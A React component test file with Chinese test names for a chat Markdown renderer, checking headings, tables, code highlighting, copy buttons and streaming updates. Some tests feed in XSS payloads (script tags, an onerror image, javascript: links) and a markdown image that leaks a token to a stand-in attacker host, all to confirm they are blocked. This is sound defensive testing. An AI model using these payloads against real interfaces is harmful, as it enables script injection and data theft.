import { render, screen, waitFor, within } from '@testing-library/react'
import * as Tooltip from '@radix-ui/react-tooltip'
import userEvent from '@testing-library/user-event'
import { beforeEach, describe, expect, it, vi } from 'vitest'
import { useMessageStore } from '../stores/messageStore'
import { ChatMarkdown } from './ChatMarkdown'
import * as codeHighlight from './codeHighlight'

function markdown(text: string) {
  return <Tooltip.Provider><ChatMarkdown text={text} /></Tooltip.Provider>
}

beforeEach(async () => {
  await useMessageStore.getState().clear()
})

describe('回复 Markdown', () => {
  it('渲染标题、强调、列表、引用、代码、链接与表格', () => {
    const { container } = render(markdown('## 检查结果\n\n**正常**，运行 `docker ps`。\n\n- 容器运行中\n- 镜像已就绪\n\n> 仅检查状态\n\n```sh\ndocker ps\ndocker images\n```\n\n[参考文档](https://example.com/docs)\n\n| 服务 | 状态 |\n| --- | --- |\n| Web | 正常 |'))
    expect(screen.getByRole('heading', { level: 2 })).toHaveTextContent('检查结果')
    expect(container.querySelector('strong')).toHaveTextContent('正常')
    expect(screen.getAllByRole('listitem')).toHaveLength(2)
    expect(container.querySelector('blockquote')).toHaveTextContent('仅检查状态')
    expect(container.querySelector('pre code')?.textContent).toBe('docker ps\ndocker images\n')
    expect(screen.getByRole('link', { name: '参考文档' })).toHaveAttribute('href', 'https://example.com/docs')
    expect(within(screen.getByRole('table')).getByRole('cell', { name: 'Web' })).toBeInTheDocument()
  })

  it('不执行原始 HTML，不允许脚本链接，保留代码示例中的 HTML 文本', () => {
    const { container } = render(markdown('<script>alert(1)</script>\n\n<img src="x" onerror="alert(1)">\n\n[危险链接](javascript:alert%281%29)\n\n```html\n<script>示例</script>\n```'))
    expect(container.querySelector('script, img')).toBeNull()
    expect(screen.getByText('危险链接')).not.toHaveAttribute('href', expect.stringContaining('javascript:'))
    expect(container.querySelector('pre code')).toHaveTextContent('<script>示例</script>')
  })

  it('拦截 Markdown 外部图片自动加载，且仅允许 http/https 链接', () => {
    const { container } = render(markdown('![状态图](https://evil.example/leak?token=secret)\n\n![](https://evil.example/pixel.png)\n\n[HTTP 链接](http://example.com/a)\n\n[邮件](mailto:ops@example.com)\n\n[数据链接](data:text/html,hi)\n\n[相对路径](/api/auth/logout)\n\n[同协议相对](http:/api/auth/logout)\n\n[协议相对](//evil.example/x)'))
    expect(container.querySelector('img')).toBeNull()
    expect(screen.getByText('状态图')).toBeInTheDocument()
    const httpLink = screen.getByRole('link', { name: 'HTTP 链接' })
    expect(httpLink).toHaveAttribute('href', 'http://example.com/a')
    expect(httpLink).toHaveAttribute('rel', 'noopener noreferrer')
    expect(screen.queryByRole('link', { name: '邮件' })).toBeNull()
    expect(screen.getByText('邮件')).toBeInTheDocument()
    expect(screen.queryByRole('link', { name: '数据链接' })).toBeNull()
    expect(screen.getByText('数据链接')).toBeInTheDocument()
    expect(screen.queryByRole('link', { name: '相对路径' })).toBeNull()
    expect(screen.getByText('相对路径')).toBeInTheDocument()
    expect(screen.queryByRole('link', { name: '同协议相对' })).toBeNull()
    expect(screen.getByText('同协议相对')).toBeInTheDocument()
    expect(screen.queryByRole('link', { name: '协议相对' })).toBeNull()
    expect(screen.getByText('协议相对')).toBeInTheDocument()
  })

  it('按声明语言着色并展示语言名称，行内代码不显示工具栏', async () => {
    const { container } = render(markdown('运行 `const port = 48100`。\n\n```TS\nconst port: number = 48100\n```\n\n```json\n{"ready": true}\n```'))
    expect(screen.getByText('TypeScript')).toBeInTheDocument()
    expect(screen.getByText('JSON')).toBeInTheDocument()
    await waitFor(() => expect(container.querySelector('pre code.language-ts .hljs-keyword')).toHaveTextContent('const'))
    await waitFor(() => expect(container.querySelector('pre code.language-json .hljs-attr')).toHaveTextContent('"ready"'))
    expect(container.querySelector('p code')?.children).toHaveLength(0)
    expect(screen.getAllByRole('button', { name: '复制代码' })).toHaveLength(2)
  })

  it('未知语言和未注明语言保留完整文本且仍可复制', () => {
    const { container } = render(markdown('```unknown-lang\n<x> & y\n```\n\n    indentation\n'))
    expect(screen.getByText('unknown-lang')).toBeInTheDocument()
    expect(screen.getByText('纯文本')).toBeInTheDocument()
    const blocks = container.querySelectorAll('pre code')
    expect(blocks[0]?.textContent).toBe('<x> & y\n')
    expect(blocks[1]?.textContent).toBe('indentation\n')
    expect(container.querySelector('[class^="hljs-"]')).toBeNull()
    expect(screen.getAllByRole('button', { name: '复制代码' })).toHaveLength(2)
  })

  it('逐块复制代码原文，键盘可操作并显示成功反馈', async () => {
    const user = userEvent.setup()
    render(markdown('```python\n  print("你好")\n\n```\n\n```sh\necho second\n```'))
    await user.tab()
    expect(screen.getAllByRole('button', { name: '复制代码' })[0]).toHaveFocus()
    await user.keyboard('{Enter}')
    await expect(navigator.clipboard.readText()).resolves.toBe('  print("你好")\n\n')
    expect(screen.getByRole('button', { name: '已复制代码' })).toBeInTheDocument()
    expect(useMessageStore.getState().messages).toEqual([])
    await user.click(screen.getByRole('button', { name: '复制代码' }))
    await expect(navigator.clipboard.readText()).resolves.toBe('echo second\n')
  })

  it('代码复制被拒时显示错误反馈', async () => {
    const user = userEvent.setup()
    vi.spyOn(navigator.clipboard, 'writeText').mockRejectedValueOnce(new Error('denied'))
    render(markdown('```sh\necho safe\n```'))
    await user.click(screen.getByRole('button', { name: '复制代码' }))
    expect(screen.getByRole('alert')).toHaveTextContent('手动复制')
    expect(useMessageStore.getState().messages).toEqual([])
  })

  it('流式未闭合围栏增量更新不重新挂载，后续文字不重复着色已完成代码', async () => {
    const highlight = vi.spyOn(codeHighlight, 'highlightCode')
    const view = render(markdown('```ts\nconst port'))
    const pre = view.container.querySelector('pre')!
    pre.scrollLeft = 40
    view.rerender(markdown('```ts\nconst port = 48100\n```'))
    expect(view.container.querySelector('pre')).toBe(pre)
    expect(pre.scrollLeft).toBe(40)
    await waitFor(() => expect(pre.querySelector('.hljs-number')).toHaveTextContent('48100'))
    const calls = highlight.mock.calls.length
    view.rerender(markdown('```ts\nconst port = 48100\n```\n\n接下来检查容器。'))
    expect(highlight).toHaveBeenCalledTimes(calls)
    expect(view.container.querySelector('pre')).toBe(pre)
    highlight.mockRestore()
  })

  it('长表格和代码分别保留键盘滚动容器，嵌套列表保留原语义', () => {
    const example = 'very-long-address-'.repeat(24)
    const { container } = render(markdown([
      '- 检查服务\n  - 核对副项',
      `| 键 | 值 |\n| --- | ---: |\n| 地址 | ${example} |`,
      `\`\`\`txt\n${example}\n\`\`\``,
    ].join('\n\n')))
    expect(within(screen.getAllByRole('listitem')[0]!).getByText('核对副项')).toBeInTheDocument()
    const tableScroller = screen.getByRole('table').parentElement
    const codeScroller = container.querySelector('pre')
    expect(tableScroller).toHaveClass('chat-markdown-table', 'hover-scrollbar')
    expect(codeScroller).toHaveClass('hover-scrollbar')
    expect(tableScroller).toHaveAttribute('tabindex', '0')
    expect(codeScroller).toHaveAttribute('tabindex', '0')
    expect(within(screen.getByRole('table')).getByRole('cell', { name: example })).toBeInTheDocument()
    expect(codeScroller!.textContent).toBe(`${example}\n`)
  })
})
